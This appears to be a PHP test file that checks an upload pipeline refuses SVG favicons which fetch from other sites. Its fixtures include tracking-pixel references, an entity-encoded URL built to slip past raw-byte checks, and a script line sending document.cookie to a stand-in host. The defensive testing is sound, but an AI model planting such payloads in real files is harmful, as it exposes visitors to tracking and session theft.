<?php

declare(strict_types=1);

use Illuminate\Support\Facades\Storage;
use Vakproef\Shared\Infrastructure\Theme\FaviconRenditions;
use Vakproef\Shared\Infrastructure\Theme\InvalidFavicon;

/*
 * PW-15: an SVG that references a third party is refused, not served.
 *
 * The brand route serves this instance's icon from its own origin, so an
 * `<image href="https://tracker.example/pixel.png">` inside the file turns our URL into a
 * tracking pixel: every visitor's browser fetches the uploader's server, and the uploader
 * learns their IP and their browser. The check that already refused `<script>` is where
 * this belongs, and the refusal names which half it found.
 *
 * The pipeline is the real one: a file staged the way the panel stages it, through
 * FaviconRenditions::store, with the public disk asserted empty afterwards.
 */

beforeEach(function (): void {
    emptySharedSchema();
    Storage::fake('public');
});

/**
 * Stages a file on the private disk the way a panel upload does, and returns its path.
 */
function stageSvg(string $name, string $contents): string
{
    Storage::disk('local')->put('appearance-uploads/'.$name, $contents);

    return 'appearance-uploads/'.$name;
}

/**
 * Stores a staged SVG and hands back the refusal it caused, or null when it was accepted.
 */
function storeSvg(string $name, string $contents): ?InvalidFavicon
{
    try {
        app(FaviconRenditions::class)->store(stageSvg($name, $contents), 'vakproef1');
    } catch (InvalidFavicon $error) {
        return $error;
    }

    return null;
}

/**
 * An SVG the parser would read as a reference to `$target`, wrapped in the one element
 * that makes it a fetch rather than a shape.
 */
function svgWithHref(string $target, string $attribute = 'href'): string
{
    return sprintf(
        '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 32 32"><image %s="%s" width="32" height="32"/></svg>',
        $attribute,
        htmlspecialchars($target, ENT_QUOTES),
    );
}

it('refuses an SVG that points at another origin through href', function (): void {
    $refused = storeSvg('tracker.svg', svgWithHref('https://tracker.example/pixel.png'));

    expect($refused)->not->toBeNull()
        ->and($refused?->reason())->toBe('external_reference')
        // The value is named, so a log line says which reference was refused and where.
        ->and($refused?->detail())->toContain('tracker.example')
        ->and($refused?->sentence())->toBe(__('panel.brand.favicon_svg_unsafe'))
        ->and(Storage::disk('public')->allFiles('brand/vakproef1'))->toBe([]);
});

it('refuses the same thing under the legacy xlink attribute', function (): void {
    $refused = storeSvg('tracker-xlink.svg', svgWithHref('https://tracker.example/pixel.png', 'xlink:href'));

    expect($refused?->reason())->toBe('external_reference')
        ->and($refused?->detail())->toContain('tracker.example')
        ->and(Storage::disk('public')->allFiles('brand/vakproef1'))->toBe([]);
});

it('refuses an external reference hidden in a url() inside a style', function (): void {
    $svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">'
        .'<rect width="32" height="32" style="fill:url(https://tracker.example/pattern.svg#p)"/></svg>';

    $refused = storeSvg('url-style.svg', $svg);

    expect($refused?->reason())->toBe('external_reference')
        ->and($refused?->detail())->toContain('tracker.example')
        ->and(Storage::disk('public')->allFiles('brand/vakproef1'))->toBe([]);
});

it('refuses a @import in a style block, which fetches another file', function (): void {
    $svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">'
        .'<style>@import url("https://tracker.example/icon.css");</style></svg>';

    $refused = storeSvg('import.svg', $svg);

    expect($refused?->reason())->toBe('external_reference')
        ->and(Storage::disk('public')->allFiles('brand/vakproef1'))->toBe([]);
});

it('refuses a reference that only looks local after an entity is decoded', function (): void {
    // A browser's parser decodes this to https://tracker.example/pixel.png; a check on the
    // raw bytes would see no scheme at all.
    $svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">'
        .'<image href="&#104;&#116;&#116;&#112;&#115;://tracker.example/pixel.png" width="32" height="32"/></svg>';

    $refused = storeSvg('encoded.svg', $svg);

    expect($refused?->reason())->toBe('external_reference')
        ->and(Storage::disk('public')->allFiles('brand/vakproef1'))->toBe([]);
});

it('refuses an SVG that carries a script as well as a reference, naming the script', function (): void {
    $svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">'
        .'<script>fetch("https://tracker.example/"+document.cookie)</script>'
        .'<rect width="32" height="32" style="fill:url(https://tracker.example/pattern.svg#p)"/></svg>';

    $refused = storeSvg('script-and-tracker.svg', $svg);

    expect($refused)->not->toBeNull()
        ->and($refused?->reason())->toBe('script')
        ->and($refused?->sentence())->toBe(__('panel.brand.favicon_svg_unsafe'))
        ->and(Storage::disk('public')->allFiles('brand/vakproef1'))->toBe([]);
});

it('says it in both languages the panel ships', function (): void {
    $sentences = [];

    foreach (['nl', 'en'] as $locale) {
        app()->setLocale($locale);
        $sentences[$locale] = storeSvg('tracker-'.$locale.'.svg', svgWithHref('https://tracker.example/pixel.png'))?->sentence();
    }

    expect($sentences['nl'])->toBe(__('panel.brand.favicon_svg_unsafe', locale: 'nl'))
        ->and($sentences['en'])->toBe(__('panel.brand.favicon_svg_unsafe', locale: 'en'))
        // One sentence per locale, and each names the reference: an admin is not asked to
        // guess which half of the rule their file broke.
        ->and($sentences['nl'])->not->toBe($sentences['en'])
        ->and($sentences['nl'])->toContain('andere site')
        ->and($sentences['en'])->toContain('another site');
});

it('still passes a plain SVG untouched, including local and inline references', function (): void {
    // The ordinary mark: a shape, a gradient used by fragment, and a data: image. Nothing
    // here is fetched from anywhere, so nothing here is refused.
    $svg = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 32 32">'
        .'<defs><linearGradient id="g"><stop offset="0" stop-color="#0a7c4a"/></linearGradient></defs>'
        .'<rect width="32" height="32" fill="url(#g)"/>'
        .'<use xlink:href="#g"/>'
        .'<image href="data:image/png;base64,iVBORw0KGgo=" width="4" height="4"/></svg>';

    $stored = app(FaviconRenditions::class)->store(stageSvg('mark.svg', $svg), 'vakproef1');

    expect($stored)->toBe('brand/vakproef1/favicon.svg')
        // Byte for byte: the admin's file is what the browser gets, and the checks above
        // are the only reason it was read at all.
        ->and(Storage::disk('public')->get($stored))->toBe($svg)
        ->and(Storage::disk('public')->allFiles('brand/vakproef1'))->toBe(['brand/vakproef1/favicon.svg']);
});
